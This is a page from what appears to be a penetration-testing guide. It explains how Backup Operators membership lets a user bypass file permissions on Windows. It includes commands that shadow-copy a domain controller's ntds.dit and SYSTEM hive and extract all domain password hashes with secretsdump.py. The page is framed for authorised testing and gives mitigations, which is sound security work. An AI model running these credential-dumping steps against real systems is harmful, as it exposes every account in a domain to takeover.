[Home](../README.md) / [Windows privilege escalation](README.md) / Windows: Privileged groups

# Backup Operators

| Reference | Details |
|---|---|
| **Summary** | Group members can read every file, whatever its permissions. |
| **Impact** | On a domain controller, disclosure of all domain password hashes. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-269](https://cwe.mitre.org/data/definitions/269.html), [CWE-522](https://cwe.mitre.org/data/definitions/522.html) |
| **Tools** | diskshadow, robocopy, secretsdump.py |
| **Remediation** | Keep the group empty and use a dedicated backup account. |
| **Practice** | 2 step-by-step tests |

## What it is

The group holds `SeBackupPrivilege` and `SeRestorePrivilege`. These ignore file permissions so that backups work. Members can also log on to domain controllers.

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Copy a protected file</b></summary>

**Goal:** Prove that file permissions are ignored.

**Method:** Copy the file in backup mode.

**Steps**

1. Open an elevated terminal and confirm the privilege with `whoami /priv`.
2. Copy an agreed file:

```cmd
robocopy /B C:\Protected C:\Test file.txt
```

</details>

<details>
<summary><b>Test 2: Copy the domain database</b></summary>

**Goal:** Show the impact on a domain controller.

**Method:** Create a shadow copy, because `ntds.dit` is locked while Windows runs.

**Steps**

1. Get written approval. The file holds every password hash of the domain.
2. Create `shadow.txt` with Windows line endings:

```
set context persistent nowriters
set metadata C:\Windows\Temp\meta.cab
add volume C: alias cdrive
create
expose %cdrive% E:
```

3. Create the copy and take the files:

```cmd
diskshadow /s shadow.txt
robocopy /B E:\Windows\NTDS C:\Test ntds.dit
reg save HKLM\SYSTEM C:\Test\SYSTEM
```

4. Read the hashes offline on an isolated machine:

```bash
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL
```

5. Remove the shadow copy and all copied files:

```cmd
diskshadow
delete shadows exposed E:
```

</details>

## Mitigation

- Keep the group empty and review it often.
- Use a separate backup account that cannot log on interactively.
- Alert on `diskshadow`, `vssadmin` and access to `ntds.dit`.

---

Previous: [SeTakeOwnershipPrivilege](06-setakeownership.md) | Next: [Event Log Readers](08-event-log-readers.md)
